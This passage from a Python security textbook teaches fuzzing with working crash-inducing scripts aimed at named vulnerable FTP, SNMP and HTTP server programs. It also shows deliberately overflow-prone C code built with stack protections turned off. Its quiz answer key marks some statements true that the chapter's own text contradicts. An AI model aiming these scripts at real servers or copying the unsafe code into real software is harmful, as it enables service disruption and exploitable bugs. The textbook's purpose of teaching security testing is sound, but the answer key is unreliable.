evilb is the variable that holds the final URL to be requested. quote_plus is used to URL-encode the term string, ensuring it is in a format suitable for inclusion in a URL. urljoin combines the base url with the encoded term. In line 11, it sends an HTTP GET request to the constructed evilb URL. The response from the server is stored in resp. If the request is successful, the script prints the text of the response from the server. If a ConnectionError occurs during the request (which might happen if the server crashes or becomes unresponsive due to the long query string), the script prints "Crashed!!".

![](images/Figure_13.4.png)

Figure 13.4: Wireshark filtering http pacckets

As we see in [Figure 13.4](#ch13.xhtml_fig13-4), in our Wireshark our payload is being sent through the GET request.

![](images/Figure_13.5.png)

Figure 13.5: Immunity Debugger attached Http.exe

In [Figure 13.5](#ch13.xhtml_fig13-5), our debugger shows that our payload crashed the HTTP server and can be found in the stack. We also see that our payload overwrites some registers EDI and EAX. Since we understand the basic concept of fuzzing, let us move on to a more advanced concept.

[Advanced fuzzing concepts with Python](#contents.xhtml_sc2_333a)

Python, with its extensive libraries and ease of use, is an ideal language for implementing advanced techniques. Below are some key concepts in advanced fuzzing techniques with Python:

*   Grammar-based fuzzing: This technique involves creating inputs based on the formal grammar of the input format (for example, XML, SQL). It is particularly effective for testing parsers and interpreters. Using the Python library pyparsing to create a parser for a specific input format and then generating test cases that conform to or intentionally break the grammar rules.
*   Code coverage-guided fuzzing: Fuzzers are guided by code coverage metrics to generate inputs that explore new execution paths, maximizing the coverage. Integrating a coverage tool like coverage.py with a fuzzer to track which parts of the code are executed and adjust inputs to explore untested paths.
*   Mutation-based fuzzing: This technique involves modifying existing inputs slightly (mutations) to find new bugs. These modifications can be based on heuristics. Using the hypothesis Python library to mutate known good inputs in structured ways to uncover edge cases.
*   Fuzzing with property-based testing: Property-based testing involves defining properties or invariants that the program is expected to maintain and then generating inputs to test these properties. Utilizing the hypothesis library to define properties and generate test cases that must adhere to these properties.
*   Fuzzing network protocols: Crafting and sending malformed packets to network services to test their resilience to unexpected or malicious input. Using Scapy, a powerful Python-based interactive packet manipulation program, to create and send unusual network packets.
*   API fuzzing: Targeting REST or SOAP APIs with unexpected or malformed data to identify vulnerabilities. Developing a Python script that sends random or malformed JSON or XML payloads to API endpoints.
*   Fuzzing file formats: Generating malformed files of various formats (for example, PDF, DOCX) to test how software processes these files.
*   Distributed fuzzing: Running multiple fuzzing instances in parallel across different machines or environments. Implementing a Python-based distributed fuzzing system using multiprocessing or distributed task queues like Celery.
*   Integrating AI/ML in fuzzing: Using Machine Learning (ML) models to predict which inputs are more likely to trigger vulnerabilities. Training a ML model using Python to analyze past fuzzing results and predict potentially vulnerable code areas or input types.

[Fuzzing network protocols with Python](#contents.xhtml_sc2_334a)

Previously, we have seen how to use a simple FTP fuzzer to generate a long buffer to the FTP protocol itself using scapy and fuzz() methods. Let us make it more advanced in testing FTP servers, including testing different FTP commands. Our target vulnerable software will be PCMan FTP Server version 2.0.7, which can be downloaded from here: [https://www.exploit-db.com/apps/9fceb6fefd0f3ca1a8c36e97b6cc925d-PCMan.7z](https://www.exploit-db.com/apps/9fceb6fefd0f3ca1a8c36e97b6cc925d-PCMan.7z). We will install the software in Windows 7 or 10\. Let us build our script:

1.  import socket
2.  import sys
3.  import time

5.  # Configuration
6.  HOST = "192.168.166.132"
7.  PORT = 21
8.  USERNAME = "anonymous"
9.  PASSWORD = "password"

11.  #FTP commands
12.  all_commands = ["USER ", "PASS ", "LIST ", "PWD ", "CWD ", "RETR ", "DELE ", "QUIT "]

14.  def  create_buffer(size):
15.  return  "A" * size

17.  def  send_command(sock, command, buffer):
18.  full_command = f"{command}{buffer}\r\n"
19.  print(f"Sending buffer size: {len(buffer)}")
20.  sock.send(full_command.encode())

22.  def  test_ftp_command(command, initial_size, increment, max_size):
23.  size = initial_size
24.  last_successful_size = None
25.  while size <= max_size:
26.  try:
27.  with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
28.  s.connect((HOST, PORT))
29.  s.recv(1024)

31.  if command != "USER "  and command != "QUIT ":
32.  send_command(s, "USER ", USERNAME)
33.  s.recv(1024)
34.  send_command(s, "PASS ", PASSWORD)
35.  s.recv(1024)

In first three lines we have imported our required modules:

*   Socket: Used to create network connections.
*   Sys: Used to access command-line arguments.
*   Time: Used to introduce delays.

Line 6 to 9 is for providing the target IP, Port, and credentials. In our case PCMan is using anonymous authentication. In line 12 it lists all FTP commands that the fuzzer will test. In line 14, we created our first function, which generates a string of "A" characters of a specified size. This is used to create the input buffer for fuzzing.

The second function we created in line 17 sends a given FTP command with the buffer to the FTP server and prints it with its buffer size for logging purposes. In line 22, this function tests a specific FTP command using different buffer sizes. initial_size, increment, and max_size determine the starting buffer size, how much it increases with each test, and the maximum buffer size, respectively.

36.  buffer = create_buffer(size)
37.  send_command(s, command, buffer)
38.  response = s.recv(1024)

40.  last_successful_size = size

42.  s.sendall(b"QUIT\r\n")
43.  s.recv(1024)

45.  except socket.error as e:
46.  print(f"Connection error at buffer size {size}: {e}")
47.  if last_successful_size is  not  None:
48.  print(f"The last successful buffer size before crash: {last_successful_size}")
49.  break

51.  size += increment
52.  time.sleep(1)

54.  if __name__ == "__main__":
55.  commands_to_test = all_commands
56.  if len(sys.argv) > 1:
57.  command_input = sys.argv[1] + " "
58.  if command_input in all_commands:
59.  commands_to_test = [command_input]
60.  else:
61.  print(f"Unknown command: {sys.argv[1]}")
62.  sys.exit(1)

64.  for command in commands_to_test:
65.  test_ftp_command(command, initial_size=200, increment=100, max_size=2000)

Inside test_ftp_command function, a loop iterates, increasing the buffer size each time, a socket connection is established to the FTP server. For commands other than USER and QUIT, it logs in using the provided credentials then it sends the specific FTP command with the increasing buffer size and captures the last successful buffer size before a connection error (indicating a potential crash). Lastly, if a socket error occurs, it prints the error and the last successful buffer size. In line 55, the Main Execution Block which checks if the script is the main program and not an imported module.

The script can accept an FTP command as a command-line argument. If an argument is provided, it tests only that specific command. For example, we want to test only (PWD), so we run out of script providing the remote IP address and PWD, like (python3 192.168.166.131 PWD). Otherwise, it tests all commands. It loops through either all FTP commands or just the specified one and calls test_ftp_command for each command with defined buffer sizes.

This script is a tool for identifying buffer overflow vulnerabilities in an FTP server. It methodically sends data of increasing size to the server, monitoring at which point (if any) the server fails, suggesting buffer overflow vulnerability. Let us test the script:

![](images/Figure_13.6.png)

Figure 13.6: PCMAN Crashed when submit ling buffer to USER command

As we see in [Figure 13.6](#ch13.xhtml_fig13-6), we run our script and it increases the buffer size in ever execution, PACMan crashed when a long buffer is being sent to USER FTP command and our script report that buffer size sent before connection reset.

We can use the same concept to test other network protocols to check buffer overflow vulnerability. There is vulnerable software in exploit-db.com called MAPLE Computer WBT SNMP Administrator version 2.0.195.15 and can be downloaded from here [https://www.exploit-db.com/apps/a3913aae166c11ddd21dca437e78c3f4-SnmpSetup.195.15.EXE](https://www.exploit-db.com/apps/a3913aae166c11ddd21dca437e78c3f4-SnmpSetup.195.15.EXE) . As per the exploit author description (SnmpAdm.exe in MAPLE WBT SNMP Administrator v2.0.195.15 has an unauthenticated remote buffer overflow via a long string to the CE Remote feature listening on Port 987, which will overwrite data on the stack/registers and allow for control of the program’s execution flow resulting in attacker supplied remote code execution. Authentication is not required for this exploit. So, let us write a fuzzer to trigger the buffer overflow:

1.  import socket
2.  import time

4.  HOST = "192.168.166.132"
5.  PORT = 987
6.  def  create_buffer(size):
7.  return  b"A" * size

9.  def  test_v_server(initial_size, increment, max_size):
10.  size = initial_size
11.  last_successful_size = None
12.  while size <= max_size:
13.  try:
14.  with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
15.  print(f"Connecting to {HOST}:{PORT}")
16.  s.connect((HOST, PORT))

18.  buffer = create_buffer(size)
19.  print(f"Sending buffer of size: {size}")
20.  s.sendall(buffer)

22.  last_successful_size = size
23.  s.close()

25.  except socket.error as e:
26.  print(f"Connection error at buffer size {size}: {e}")
27.  if last_successful_size is  not  None:
28.  print(f"The last successful buffer size before crash: {last_successful_size}")
29.  break

31.  size += increment
32.  time.sleep(5)

34.  if __name__ == "__main__":
35.  test_v_server(initial_size=10000, increment=1000, max_size=60000)

We imported our modules and provided the remote host and port. Lines 6 and 7 create a buffer (a sequence of bytes) of a specified size. It returns a string of "A" characters (b"A" indicates a byte string). In line 9, we created a function that tests the server’s handling of data of different sizes.initial_size, increment, and max_size determine the starting buffer size, the amount by which the buffer size increases with each test, and the maximum buffer size. Inside the function It establishes a TCP connection to the server (HOST: PORT) and then it creates a loop that runs from initial_size to max_size, increasing the buffer size by increment each time. The last_successful_size variable keeps track of the last buffer size sent successfully before an error occurs and the last_successful_size variable keeps track of the last buffer size sent successfully before an error occurs. Let test our script:

![](images/Figure_13.7.png)

Figure 13.7: SNMP Administrator crashed and got access violation

As we see in [Figure 13.7](#ch13.xhtml_fig13-7), SNMP Administrator has cashed and reported access violation. In the next part we will go more details on fuzzing executable.

[Creating fuzzers for executables](#contents.xhtml_sc2_335a)

Fuzzing executables, particularly those without available source code, poses unique challenges. In this context, Python can be an excellent tool for developing fuzzers due to its versatility and the powerful libraries available for network communication, binary data handling, and system interaction. This section explores how Python can be used to create fuzzers for executables, focusing on black-box fuzzing techniques. Fuzzing executables typically involves providing a range of unexpected or malformed inputs to an application to observe its behavior and identify vulnerabilities such as crashes, buffer overflows, or memory leaks. In the absence of source code, this process is often termed as black-box fuzzing.

The first step in fuzzing is generating inputs. Python’s extensive libraries allow for creating a wide range of inputs, from simple strings to complex binary data structures. Python’s subprocess module can be used to launch executables with different inputs. This allows fuzzers to automate the process of running the program multiple times with varied inputs. Python’s logging capabilities are useful for recording the outcomes of different inputs, which is crucial for analyzing the results of the fuzzing process. Advanced fuzzers might use tools to monitor memory usage of the executable, detecting potential memory leaks or other issues. While more challenging in black-box scenarios, some fuzzers attempt to approximate code coverage to refine their fuzzing inputs.

However, there are some limitations like for example without access to the source code, understanding why a particular input causes a failure can to be challenging. The fuzzer needs to replicate the application’s production environment to ensure accurate results.

[Famous tools used in fuzzing executables](#contents.xhtml_sc2_336a)

Following are the famous tools used in fuzzing executables:

*   American Fuzzy Lop (AFL): AFL is a widely used, open-source fuzzing tool that automates the process of input generation and crash detection. It’s known for its efficiency in generating inputs that exercise unexplored code paths. AFL uses instrumentation techniques to monitor the program’s execution path and gradually evolve input cases to explore new paths. It can be downloaded from here. [https://github.com/google/AFL](https://github.com/google/AFL).
*   Peach Fuzzer: Peach is a smart fuzzer that is capable of performing both generation-based and mutation-based fuzzing. It is known for its flexibility and support for a wide range of protocols and file formats. Peach can model complex data structures, making it suitable for testing applications that expect structured inputs. It can be downloaded from here [https://peachtech.gitlab.io/peach-fuzzer-community/](https://peachtech.gitlab.io/peach-fuzzer-community/). There are many other tools out there that are used to fuzz executables. Let go deep in fuzzing both Windows and Linux executables.
*   Sulley: Sulley is an extensive, fully automated, and highly configurable fuzzing framework designed to help security researchers and developers identify vulnerabilities in software and networks. It supports a wide range of protocols and can monitor the health of the target system to ensure the most effective fuzzing process, automatically generating and sending test cases that contain potentially disruptive payloads to expose bugs or security flaws. You can download it from here: https://github.com/OpenRCE/sulley.

[Fuzzing Windows executables](#contents.xhtml_sc2_337a)

Fuzzing executable files is an essential process in software security, particularly for identifying and mitigating potential vulnerabilities. This technique involves deliberately feeding a wide array of unexpected or malformed inputs to an executable program to test how it handles such scenarios. The primary goal of fuzzing is to provoke software errors or crashes, revealing underlying security issues like buffer overflows, memory leaks, or other weaknesses that standard testing procedures might overlook. By pushing software to its limits in controlled environments, developers can identify and rectify these vulnerabilities before they become exploitable in real-world applications. Consequently, fuzzing is a proactive approach to enhancing software reliability and fortifying its defense against potential cyber-attacks. Let us create a vulnerable code in C and create a Python fuzzer to test that code:

1.  #include <stdio.h>
2.  #include <string.h>

4.  void  vulnerable_function(char *input) {
5.  char buffer[100];
6.  strcpy(buffer, input); // Vulnerable to buffer overflow
7.  }

9.  int  main(int argc, char *argv[]) {
10.  if (argc > 1) {
11.  vulnerable_function(argv[1]);
12.  printf("Input processed.\n");
13.  } else {
14.  printf("Please provide an input string.\n");
15.  }
16.  return  0;
17.  }

In the code above, we have created a simple C code which will have an unsafe use of strcpy, which does not check the length of the input. We can compile that code in two ways: We can use Visual Studio in Windows and compile it or if we want to compile in Linux, we can use a cross-compiler that can generate Windows executables from your Linux environment. One popular tool for this purpose is mingw-w64, a cross-compiler that can create 32-bit and 64-bit Windows binaries. To install mingw-w64 Linux use the following:

*   sudo apt update
*   sudo apt install mingw-w64

Once mingw-w64 is installed, you can compile your C program into a Windows executable. Assuming your C file is named vulnerable.c, use the following command:

x86_64-w64-mingw32-gcc vulnerable.c -o vulnerable.exe -fno-stack-protector

![](images/Figure_13.8.png)

Figure 13.8: Compiled C code

This command uses the x86_64-w64-mingw32-gcc compiler (part of mingw-w64) to compile the C program into an executable (vulnerable.exe) that can run on Windows, including Windows 7\. We see in [Figure 13.8](#ch13.xhtml_fig13-8) that the simple C program takes only input, but when given long characters, it crashes. Now let us create our script:

1.  import subprocess
2.  import sys

4.  def  create_buffer(size):
5.  return  "A" * size

7.  def  fuzz(exe_path, initial_size, increment, max_size):
8.  size = initial_size
9.  while size <= max_size:
10.  buffer = create_buffer(size)
11.  print(f"Testing with buffer size: {size}")

13.  try:
14.  # Directly running the Windows executable
15.  process = subprocess.run([exe_path, buffer], check=True, timeout=5)
16.  except subprocess.CalledProcessError:
17.  print(f"Crash occurred at buffer size: {size}")
18.  break  # Exit the loop if a crash occurs
19.  except subprocess.TimeoutExpired:
20.  print(f"No crash with buffer size: {size}")

22.  size += increment

24.  if __name__ == "__main__":
25.  if len(sys.argv) < 2:
26.  print("Usage: python fuzzer.py <path_to_exe>")
27.  sys.exit(1)

29.  exe_path = sys.argv[1]
30.  fuzz(exe_path, initial_size=100, increment=100, max_size=2000)

In the code above, we used subprocess, which is used to run external commands and executables. We used sys which is used for accessing command-line arguments. The function that generates a string consisting of repeated "A" characters. The length of this string is determined by the size parameter. In line 7, this is the main fuzzing function. It takes four parameters: exe_path (the path to the executable to be fuzzed), initial_size (the initial size of the input buffer), increment (how much to increase the buffer size in each iteration), and max_size (the maximum buffer size to test). Inside the loop it starts at initial_size and increases the buffer size by increment in each iteration until it reaches max_size. In each iteration, it calls the external executable (specified by exe_path) with the current buffer as an argument.

The script uses a try-except block to handle potential errors during the execution of the executable. If subprocess.run throws a CalledProcessError, it indicates the executable crashed with the current buffer size, and the script prints the size at which the crash occurred. If a TimeoutExpired exception is caught, it indicates the executable did not crash within the specified timeout (5 seconds), and the script proceeds to the next buffer size. Finally, we have the main execution block. Let us run our script:

![](images/Figure_13.9.png)

Figure 13.9: Vulnerable program crashed due submitted long buffer

We see in [Figure 13.9](#ch13.xhtml_fig13-9) that when we run our fuzzer, it increases buffer size, and when we send 200 buffer size, the vulnerable program crashes.

[Fuzzing Linux executables](#contents.xhtml_sc2_338a)

Fuzzing executable files in Linux environments is a crucial practice in software security aimed at uncovering and addressing potential vulnerabilities. This process involves intentionally supplying a range of abnormal, malformed, or unexpected inputs to Linux executable programs. The objective is to trigger software errors or crashes, thereby exposing underlying security flaws such as buffer overflows, memory corruption, or other susceptibilities that might not be evident during conventional testing. Fuzzing in Linux is particularly significant due to the operating system’s widespread use in servers and critical systems, making it a frequent target for cyberattacks. By rigorously testing software under extreme conditions within controlled settings, developers can identify and fix these vulnerabilities, significantly enhancing the software’s robustness and security in a Linux environment. This proactive approach is vital for maintaining the integrity and reliability of software in the face of evolving cyber threats. So, let us create a C code vulnerable to buffer, heap, stack, and integer overflow and create a fuzzer script that can identify those vulnerabilities.

1.  #include <stdio.h>
2.  #include <stdlib.h>
3.  #include <string.h>
4.  #include <limits.h>

6.  void  buffer_overflow(char *input) {
7.  char buffer[100];
8.  strcpy(buffer, input);
9.  }

11.  void  heap_overflow(char *input) {
12.  char *buffer = (char *)malloc(100 * sizeof(char));
13.  if (buffer == NULL) {
14.  exit(1);
15.  }
16.  strcpy(buffer, input);
17.  free(buffer);
18.  }

20.  void  integer_overflow(int input) {
21.  int max_int = INT_MAX;
22.  int result = max_int + input;
23.  printf("Result of integer overflow: %d\n", result);
24.  }

26.  int  main(int argc, char *argv[]) {
27.  if (argc != 4) {
28.  printf("Usage: %s <buffer_input> <heap_input> <integer_input>\n", argv[0]);
29.  return  1;
30.  }
31.  buffer_overflow(argv[1]);
32.  heap_overflow(argv[2]);
33.  integer_overflow(atoi(argv[3]));
34.  printf("Processed input.\n");
35.  return  0;
36.  }

This C code snippet demonstrates three types of common vulnerabilities in C programs: Buffer overflow, heap overflow, and integer overflow. Let us break down each function:

*   Buffer overflow (buffer_overflow function): This function takes a character string input as an argument. It declares a local character array buffer of size 100\. Strcpy (buffer, input); copies the input string into buffer without checking the length of input. If input is longer than 99 characters (plus the null terminator), it will overflow buffer, potentially overwriting adjacent memory and causing undefined behavior or security vulnerability.
*   Heap overflow (heap_overflow function): This function dynamically allocates a memory block of 100 characters on the heap using malloc. If memory allocation fails (buffer == NULL), the program exits. strcpy (buffer, input); is used again to copy the input into the allocated buffer. Similar to the buffer overflow scenario, if input exceeds 99 characters, it will lead to a heap overflow, corrupting the heap and possibly leading to security issues. The allocated memory is freed using free(buffer);.
*   Integer overflow (integer_overflow function): This function demonstrates an integer overflow scenario. It takes an integer input and adds it to INT_MAX, the maximum value an int can hold. Adding any positive number to INT_MAX results in an overflow, causing the result to wrap around and produce a value that is not the actual arithmetic sum. This is printed out. Integer overflows can lead to unexpected behavior and vulnerabilities, particularly in calculations involving size or memory allocation.
*   Main function (main): The main function checks if exactly four arguments are provided (including the program name). If not, it prints usage instructions and returns 1 (indicating an error). If the correct number of arguments is provided, it calls buffer_overflow, heap_overflow, and integer_overflow with the respective arguments. After processing the inputs, it prints "Processed input".

This code is intentionally designed to demonstrate these vulnerabilities and is unsafe for practical use. It can be used as an educational tool to understand how such vulnerabilities manifest in C programming. Now let us compile the C code to ELF format using the following command. gcc -o advanced_vulnerable -fno-stack-protector -z execstack advanced_vulnerable.c

We used the GCC compiler and used -fno-stack-protector This flag disables the stack protection mechanism. We used -z execstack This option tells the linker to mark the stack as executable.

![](images/Figure_13.10.png)

Figure 13.10: Vulnerable C code

As we see in [Figure 13.10](#ch13.xhtml_fig13-10), the C code takes three inputs. Every input triggers different vulnerabilities for heap, buffer, and integer overflow. Let us create our fuzzer script:

1.  import subprocess
2.  import random
3.  import string
4.  import sys

6.  def  random_string(length):
7.  return  ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(length))

9.  def  random_int():
10.  # Generate integers that are closer to the limits
11.  if random.choice([True, False]):
12.  return sys.maxsize - random.randint(0, 100)
13.  else:
14.  return -sys.maxsize + random.randint(0, 100)

16.  def  guess_vulnerability(stderr, buffer_length, heap_length, integer_input):
17.  if  "corrupted top size"  in stderr:
18.  return  "Heap Overflow"
19.  elif buffer_length >= 100  and buffer_length < 200: # Adjusted range for buffer overflow
20.  return  "Buffer Overflow"
21.  elif abs(int(integer_input)) >= sys.maxsize // 2:
22.  return  "Integer Overflow"
23.  return  "Unknown"

In the above code, we have imported the following:

*   subprocess: Used to run external commands and programs.
*   random: For generating random data.
*   string: Provides access to string constants like ASCII letters and digits.
*   sys: To access system-specific parameters and functions, like maximum integer size.
*   In line 6 random_string(length): Generates a random string of a specified length, composed of ASCII letters and digits.
*   In line 9 random_int(): It generates a random integer close to the system’s maximum or minimum integer size.
*   In line 16 it analyzes the standard error output and input sizes to guess the type of vulnerability that might have caused a crash.

24.  def  fuzz(program, iterations, start_length, max_length):
25.  for i in range(iterations):
26.  # Adjusting input lengths for buffer and heap separately
27.  buffer_input = random_string(random.randint(100, 150))
28.  heap_input = random_string(random.randint(200, 250))
29.  integer_input = str(random_int())

31.  command = [program, buffer_input, heap_input, integer_input]
32.  process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
33.  stdout, stderr = process.communicate()

35.  stderr_decoded = stderr.decode('utf-8')
36.  if process.returncode != 0:
37.  vulnerability = guess_vulnerability(stderr_decoded, len(buffer_input), len(heap_input), integer_input)
38.  print(f"Iteration {i + 1}: Crash detected!")
39.  print(f"Likely Vulnerability: {vulnerability}")
40.  print(f"STDOUT: {stdout.decode('utf-8')}")
41.  print(f"STDERR: {stderr_decoded}")

43.  if __name__ == "__main__":
44.  program_path = './advanced_vulnerable'
45.  iterations = 1000
46.  fuzz(program_path, iterations, 100, 250)

In line 25, the main function of the script, which performs fuzz testing on a specified program. It repeatedly runs the program with randomly generated inputs to try and cause crashes and then analyzes those crashes.

The fuzzing logic is script creates random inputs for buffer, heap, and integer values, then runs the target program (program_path) with these inputs using the subprocess.Popen command. After the program executes, it checks the output. If the program crashes (indicated by a non-zero return code), the script attempts to determine the type of vulnerability that caused the crash based on the error message and the nature of the inputs. The fuzzer is designed to make educated guesses about potential vulnerabilities like buffer overflows, heap overflows, and integer overflows based on the program’s behavior and the error messages.

When the script is run, it sets the path to the target program ('./advanced_vulnerable'), the number of iterations (1000), and the range of input lengths, then starts the fuzzing process. For each crash detected, the script prints out details such as the iteration number, the likely vulnerability, and the standard output and error messages from the program. Now, let us run our script:

![](images/Figure_13.11.png)

Figure 13.11: Python ELF fuzzer script

As we see in [Figure 13.11](#ch13.xhtml_fig13-11), when run our script first it test the first output which is reported malloc() heap overflow and the next input reported a buffer overflow based on long payload being sent. In the next part of this chapter, we will go more in-depth on fuzzing web applications.

[Creating fuzzers for web applications](#contents.xhtml_sc2_339a)

In the ever-evolving landscape of web technology and cybersecurity, fuzzing has emerged as a crucial methodology for enhancing the security and robustness of web applications, particularly those running on standard ports like 80 (HTTP) and 443 (HTTPS). As the primary gateways for internet communication, these ports are frequent targets for malicious attacks, making their security paramount for maintaining the integrity and reliability of web services.

Web applications often interact with a multitude of inputs from users and other systems. Fuzzing helps discover how these applications behave under unexpected or malformed input conditions, uncovering potential security vulnerabilities like buffer overflows, SQL injections, cross-site scripting, and more. By identifying vulnerabilities early in the development lifecycle, fuzzing aids in preempting potential security breaches. This is particularly crucial for applications on ports 80 and 443, which are exposed to the internet and are common points of entry for cyber-attacks. Modern web applications are complex and often involve multiple components like APIs, databases, and third-party services. Fuzzing helps ensure that the interactions between these components are secure and resilient to malicious inputs. We are going to use one of the applications in exploit-db, which is File Sharing Wizard version 1.5.0, which uses HTTP as a file-sharing server. According to the exploit author, the application is vulnerable to POST request Overflow, and also it is overwriting the SEH. The application can be downloaded from here [https://www.exploit-db.com/apps/da3a3626f99a85f9ab59ab77f083ff80-fs-wizard-setup.exe](https://www.exploit-db.com/apps/da3a3626f99a85f9ab59ab77f083ff80-fs-wizard-setup.exe). Now let us create our fuzzer script:

1.  import requests
2.  import sys

4.  def  create_payload(size):
5.  return  "A" * size

7.  def  fuzz_url(base_url, initial_size, increment, max_size):
8.  size = initial_size
9.  while size <= max_size:
10.  payload = create_payload(size)
11.  print(f"Testing with payload size: {size}")

13.  # For GET Request
14.  try:
15.  response = requests.get(f"{base_url}?q={payload}", timeout=5)
16.  print(f"GET request response: {response.status_code}")
17.  except requests.exceptions.RequestException as e:
18.  print(f"GET request failed at payload size {size}: {e}")
19.  break

21.  # For POST Request
22.  try:
23.  response = requests.post(base_url, data={'data': payload}, timeout=5)
24.  print(f"POST request response: {response.status_code}")
25.  except requests.exceptions.RequestException as e:
26.  print(f"POST request failed at payload size {size}: {e}")
27.  break

29.  size += increment

31.  if __name__ == "__main__":
32.  if len(sys.argv) < 2:
33.  print("Usage: python fuzzer.py <base_url>")
34.  sys.exit(1)

36.  base_url = sys.argv[1]
37.  fuzz_url(base_url, initial_size=200, increment=100, max_size=2000)

In the code above, we imported:

*   requests: A popular Python library for making HTTP requests.
*   sys: A Python module that provides access to some variables used or maintained by the interpreter, like command-line arguments.

Next, we created our payload generation functions. In line 7 the main function of the script, designed to perform fuzzing on the specified base_url. It sends HTTP requests with payloads of increasing size, starting from initial_size, and increases by increment with each iteration until it reaches max_size.

Inside the fuzzing loop it iterates over the payload sizes. For each size, it sends both a GET and a POST request with the generated payload. The payload for GET requests is appended as a query parameter (?q={payload}), and for POST requests, it is sent as form data (data={'data': payload}).

The script uses try-except blocks to handle potential exceptions (like timeouts, connection errors) from the requests library. After each request, it logs the HTTP response status code. If any request fails, it prints the error and the payload size at which the failure occurred and then breaks out of the loop and finally our main execution block. Let us run our script:

![](images/Figure_13.12.png)

Figure 13.12: File Sharing Wizard crash

We see in [Figure 13.12](#ch13.xhtml_fig13-12), when we run our fuzzer it keep increase the buffer every time in both GET and POST request and show the status code for every request it sends till it shows our program crashed when submitting the 1100 buffer size.

[Challenges and limitations of fuzzing with Python](#contents.xhtml_sc2_340a)

Fuzzing is a software testing technique that involves providing invalid, unexpected, or random data as inputs to a computer program. When using Python for fuzzing, there are several challenges and limitations that testers might encounter:

*   Python, being an interpreted language, often suffers from slower execution times compared to compiled languages like C or C++. This can be a significant drawback in fuzzing, where the speed of executing test cases directly impacts the overall efficiency of the process. Python’s memory consumption can be relatively high, which may lead to inefficiencies, especially when fuzzing applications that are themselves resource-intensive or when running large-scale fuzzing campaigns.
*   Fuzzing often requires manipulating binary data, which can be less straightforward in Python compared to languages that offer more direct control over memory and data types. Also sometimes necessitates close interaction with low-level system components or hardware. Python’s high-level nature may pose challenges in such scenarios, requiring additional layers or bridges (like ctypes or cffi) for integration. Python’s automatic garbage collection can be unpredictable and may interfere with the timing and performance aspects of fuzz testing, especially in time-sensitive applications.
*   Python abstracts away many details of the underlying execution environment, which is generally beneficial for development but can be a limitation for fuzzing where fine-grained control might be necessary. For advanced fuzzing features, Python often relies on third-party libraries. The quality and maintenance of these libraries can vary, potentially affecting the reliability and robustness of the fuzzing process. Also Python, especially in managed environments, can have restrictions that limit the ability to perform certain low-level operations, which can be a hurdle in designing effective fuzzers.

In the end despite these challenges, Python remains a popular choice for fuzzing due to its simplicity, extensive library support, and the ease of writing and maintaining scripts. Testers often balance these limitations with the benefits Python offers, sometimes integrating it with tools written in other languages to harness the best of both worlds.

[Conclusion](#contents.xhtml_sc2_341a)

In the first part of this chapter, we started with the theoretical part of the importance of fuzzing in security testing moving to the fundamentals of Python in fuzzing. We have learned about different types of fuzzing techniques and their approach, advantages and challenges.

In the second part, we started the technical part by creating a basic fuzzer script and analyzing the payload through Wireshark. Also, we have gone deep and learned how to create advanced fuzzer scripts target network protocols such as FTP, and CM. We learned how to create vulnerable code in C and compiled and create fuzzer to test executable files in both system windows and Linux. We moved to how to test web applications in terms of testing GET and POST request against buffer overflow vulnerabilities. We end the chapter by understating the challenges and limitations of fuzzing with Python.

[General questions](#contents.xhtml_sc2_342a)

1.  Mutation-based fuzzing test inputs are generated from scratch based on a model or specification of valid input formats. True/false
2.  Smart fuzzing involves crafting inputs that are more likely to trigger certain behaviors or states in the software, based on some intelligence or understanding of the system. True/false
3.  Dump fuzzing has some knowledge of the internal structures (like memory layout, input formats) but does not require full access to the source code. True/false
4.  Code Coverage-Guided Fuzzing: The technique involves modifying existing inputs slightly (mutations) to find new bugs. True/false
5.  Peach Fuzzer: uses instrumentation techniques to monitor the program’s execution path and gradually evolve input cases to explore new paths. True/false
6.  fno-stack-protector: This flag disables the stack protection mechanism. True/false

[Programming questions](#contents.xhtml_sc2_343a)

1.  Random module is for generating random data. True/false
2.  String provides access to string constants like ASCII letters and digits. True/false

[Answers](#contents.xhtml_sc3_343aa)

General Questions:

1.  False
2.  True
3.  False
4.  True
5.  True
6.  True

Programming Questions:

1.  True
2.  True

[Programming challenge](#contents.xhtml_sc2_344a)

Adam is working as a software engineer in a company which is developing a new mail server. Adam’s boss is asking him to find possible vulnerabilities in SMTP and POP3 protocol. Find software in exploit-db that is vulnerable to remote SMTP and POP3 buffer overflow and write a fuzzer that can identify the bug.

[Further readings](#contents.xhtml_sc2_345a)

*   [https://github.com/AFLplusplus/AFLplusplus](https://github.com/AFLplusplus/AFLplusplus)
*   [https://owasp.org/www-community/Fuzzing](https://owasp.org/www-community/Fuzzing)
*   [https://www.fuzzingbook.org/](https://www.fuzzingbook.org/)
*   [https://portswigger.net/burp/documentation/desktop/extensions/creating](https://portswigger.net/burp/documentation/desktop/extensions/creating)

# [CHAPTER 14ChatGPT with Python](#contents.xhtml_ch14a)

[Introduction](#contents.xhtml_sc2_346a)

Chatbot Generative Pre-trained Transformer (ChatGPT) has revolutionized the way we interact with machine learning models. It is a variant of the Generative Pre-trained Transformer (GPT) models, trained specifically for understanding and generating human-like text. The capabilities of ChatGPT extend far beyond basic text generation, making it a powerful tool in the field of Python programming. Some of them are:

*   Natural language understanding and generation: ChatGPT excels in understanding context and nuances in language, enabling it to provide relevant and coherent responses. This feature is particularly useful in applications like chatbots, customer support systems, and automated content creation.
*   Code generation and completion: One of the most exciting features for Python programmers is ChatGPT’s ability to generate code snippets and complete partial code. This can significantly speed up the coding process and assist in debugging and optimizing existing code.
*   Integration with Python applications: ChatGPT can be seamlessly integrated into Python applications. This integration allows developers to leverage its capabilities in various domains, such as web development, data analysis, machine learning, and more.
*   Learning and adaptation: ChatGPT can learn from interactions, making it possible to train the model on specific datasets or use cases, which can be highly beneficial for customized Python applications.

[Structure](#contents.xhtml_sc2_347a)

In this chapter, we will discuss the following topics:

*   Generating and completing code
*   Enhancing code quality and efficiency
*   Leveraging ChatGPT in Machine Learning projects
*   Integrating ChatGPT with Python libraries and frameworks
*   Challenges and best practices in ChatGPT-Python integration

[Objectives](#contents.xhtml_sc2_348a)

This chapter aims to provide a comprehensive guide on using ChatGPT with Python in offensive cyber security. We will learn how to use ChatGPT to generate and complete Python codes, enhance the quality and efficiency of Python code for effective tasks, and use ChatGPT effectively in ML projects. We will also learn how ChatGPT can be integrated with Python libraries and frameworks. Finally, we will understand the challenges and best practices in ChatGPT-Python integration.

[Generating and completing code](#contents.xhtml_sc2_349a)

